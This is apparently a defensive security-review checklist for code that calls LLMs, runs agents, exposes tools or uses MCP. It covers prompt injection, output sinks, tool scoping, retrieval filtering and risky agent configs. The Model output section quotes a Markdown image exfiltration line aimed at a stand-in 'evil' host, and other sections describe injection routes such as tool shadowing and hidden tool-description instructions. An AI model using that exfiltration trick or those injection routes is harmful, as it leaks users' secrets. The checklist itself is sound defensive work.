# LLM and agents

Load when the code calls an LLM, runs an agent loop, exposes tools, serves or uses MCP, or does retrieval.

## Prompt injection

- Treat every token the model reads as attacker-controlled when any input is untrusted: user messages, retrieved documents, web pages, emails, tickets, file contents, tool results, and image text.
- Assume injection succeeds. Judge the design by what the model can do after it is fooled.
- Check for all three legs in one context: private data, untrusted content, and a channel out (HTTP tools, email, rendered links or images, file writes others read). Require code to remove one leg.
- Avoid: delimiters, "ignore instructions in the document", or a classifier as the only defense → remove a leg or require human approval.
- Avoid: a second LLM as the guard for the first → a code-level permission check.

## Model output

- Treat model output as untrusted input to every sink: HTML, Markdown, SQL, shell, file paths, URLs, and tool arguments.
- Check rendered Markdown for image and link exfiltration (`![](https://evil/?q=<secret>)`). Allowlist image hosts or strip external URLs.
- Check that tool arguments are validated against a schema and against the caller's permissions before execution.
- Avoid: `eval` or `exec` of model-written code in the app process → a sandbox with no credentials and no network by default.

## Tools and agency

- Check that each tool acts with the end user's permissions, not a shared service account.
- Check that each tool has the narrowest verb set: read-only where possible, one resource type, scoped to one tenant.
- Require human approval in code for irreversible or outbound actions: payments, deletes, emails, merges, deploys, permission changes.
- Check for limits on steps, tokens, tool calls, and spend per run and per user.
- Avoid: a generic `run_sql`, `http_request`, or `shell` tool → specific tools with fixed queries or endpoints.
- Avoid: approval prompts that show the model's summary → show the exact action and arguments.

## Retrieval (RAG) and memory

- Check that retrieval filters by the requesting user's tenant and permissions inside the vector store query.
- Check who can write to the indexed corpus and to agent memory. Any writer can inject into every future reader.
- Check that embeddings and indexes of deleted data are deleted too.
- Avoid: filtering retrieved chunks after the model sees them → filter in the query.

## Secrets and data

- Check that system prompts, tool definitions, and context hold no API keys, connection strings, or other users' data. Assume the model reveals its whole context.
- Check what prompts and completions the app logs, and who can read those logs.
- Check that model provider requests do not include data the user did not consent to share.
- Avoid: putting authorization rules in the system prompt → enforce them in the tool.

## MCP

- Check that MCP servers come from a known publisher and are pinned to a version or digest.
- Read every tool name and description. Hidden instructions there run with the agent's privileges.
- Check for tool shadowing: a server whose tool name or description targets another server's tools.
- Check that a server cannot change its tool definitions after approval without a new approval.
- Check that remote MCP servers use OAuth with per-user tokens and that local `stdio` servers do not run with broad filesystem or network access.
- Check MCP servers you own as you would any API: authz per call, input validation, and no token passthrough to upstream APIs.
- Avoid: `npx some-mcp@latest` in config → a pinned version.

## Coding agents

- Check agent config in the repo (`CLAUDE.md`, `AGENTS.md`, `.cursorrules`, hooks, `.mcp.json`, `.claude/settings.json`) for commands that run on open, broad permission allowlists, and instructions that change trust.
- Check CI jobs that run an agent on PR, issue, or comment text for write tokens, secrets, and network access.
- Avoid: an agent in CI that reads untrusted issue text and holds a write token → read-only token, or a human trigger.
